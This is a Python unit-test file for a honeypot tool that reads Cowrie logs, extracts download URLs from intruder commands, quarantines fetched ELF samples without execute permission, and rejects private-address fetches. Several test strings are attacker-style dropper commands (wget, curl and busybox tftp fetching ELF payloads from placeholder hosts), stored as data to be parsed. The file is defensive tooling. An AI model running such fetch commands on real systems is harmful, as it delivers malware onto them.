"""Unit tests for the Cowrie download quarantine watcher."""

import json
import sys
from pathlib import Path

import pytest

sys.path.insert(0, str(Path(__file__).resolve().parents[1]))

from layer3_quarantine.quarantine_elf import (  # noqa: E402
    CowrieLogWatcher,
    extract_download_targets,
    fetch_url,
    parse_elf_metadata,
    store_payload,
)


def make_elf(machine: int = 62, byte_order: str = "little", elf_class: int = 2) -> bytes:
    """Build the minimal ELF header bytes needed for architecture tests."""
    header = bytearray(64)
    header[:4] = b"\x7fELF"
    header[4] = elf_class
    header[5] = 1 if byte_order == "little" else 2
    header[6] = 1
    header[18:20] = machine.to_bytes(2, byte_order)
    return bytes(header)


def test_extracts_wget_and_curl_urls_without_running_commands():
    """HTTP(S) download URLs are found in commands and chained expressions."""
    targets = extract_download_targets(
        "wget -qO /tmp/a.elf http://example.invalid/a.elf && curl -fsSL https://example.invalid/b.elf -o /tmp/b.elf"
    )

    assert [target.url for target in targets] == [
        "http://example.invalid/a.elf",
        "https://example.invalid/b.elf",
    ]
    assert [target.tool for target in targets] == ["wget", "curl"]


def test_extracts_common_tftp_forms():
    """BusyBox and standard TFTP get commands become TFTP URLs."""
    first = extract_download_targets("busybox tftp -g -r /tmp/agent.elf 203.0.113.9")
    second = extract_download_targets("tftp 203.0.113.9 -c get /firmware.bin")

    assert first[0].url == "tftp://203.0.113.9/tmp/agent.elf"
    assert second[0].url == "tftp://203.0.113.9/firmware.bin"


def test_elf_machine_and_endianness_are_parsed():
    """ELF e_machine is decoded in the byte order declared by the header."""
    little = parse_elf_metadata(make_elf(machine=62, byte_order="little"))
    big = parse_elf_metadata(make_elf(machine=40, byte_order="big", elf_class=1))

    assert little["is_elf"] is True
    assert little["elf_class"] == 64
    assert little["e_machine"] == 62
    assert little["architecture"] == "x86_64"
    assert big["endianness"] == "big"
    assert big["elf_class"] == 32
    assert big["architecture"] == "arm"


def test_non_elf_and_truncated_elf_are_handled():
    """Unknown and malformed content are classified without executing it."""
    assert parse_elf_metadata(b"not an executable")["is_elf"] is False
    assert parse_elf_metadata(b"\x7fELF")["architecture"] == "truncated_elf"


def test_store_payload_hashes_content_and_writes_canonical_jsonl(tmp_path):
    """Stored samples are content-addressed and metadata uses required fields."""
    payload = make_elf()
    quarantine_dir = tmp_path / "quarantine"
    metadata_path = tmp_path / "logs" / "quarantine.jsonl"
    event = {"src_ip": "198.51.100.23", "session": "session-1", "timestamp": "2026-01-01T00:00:00Z"}

    record = store_payload(payload, "https://example.invalid/a.elf", quarantine_dir, metadata_path, event, "wget")
    stored = Path(str(record["stored_path"]))
    lines = metadata_path.read_text(encoding="utf-8").splitlines()
    logged = json.loads(lines[0])

    assert stored.read_bytes() == payload
    assert stored.suffix == ".elf"
    assert not (stored.stat().st_mode & 0o111)
    assert record["IP-Adresse"] == "198.51.100.23"
    assert logged["Session_ID"] == "session-1"
    assert logged["Angriffskategorie"] == "download_capture"
    assert logged["e_machine"] == 62
    assert logged["sha256"] == record["sha256"]


def test_watcher_uses_injected_downloader_and_ignores_other_events(tmp_path):
    """The watcher can be tested without network access or command execution."""
    watcher = CowrieLogWatcher(
        cowrie_log=tmp_path / "cowrie.json",
        quarantine_dir=tmp_path / "quarantine",
        metadata_path=tmp_path / "logs" / "events.jsonl",
        state_file=tmp_path / "logs" / "offset.json",
        downloader=lambda _url: make_elf(),
    )
    unrelated = json.dumps({"eventid": "cowrie.login.failed", "input": "wget https://example.invalid/a"})
    command = json.dumps(
        {
            "eventid": "cowrie.command.input",
            "input": "wget https://example.invalid/a.elf",
            "src_ip": "198.51.100.9",
            "session": "cowrie-session",
            "timestamp": "2026-01-01T00:00:00Z",
        }
    )

    assert watcher.process_line(unrelated) == []
    records = watcher.process_line(command)

    assert len(records) == 1
    assert records[0]["tool"] == "wget"
    assert records[0]["Session_ID"] == "cowrie-session"


def test_private_fetch_destination_is_rejected_before_network_io():
    """The downloader refuses loopback/private destinations to prevent SSRF."""
    with pytest.raises(ValueError, match="non-public"):
        fetch_url("http://127.0.0.1/private")
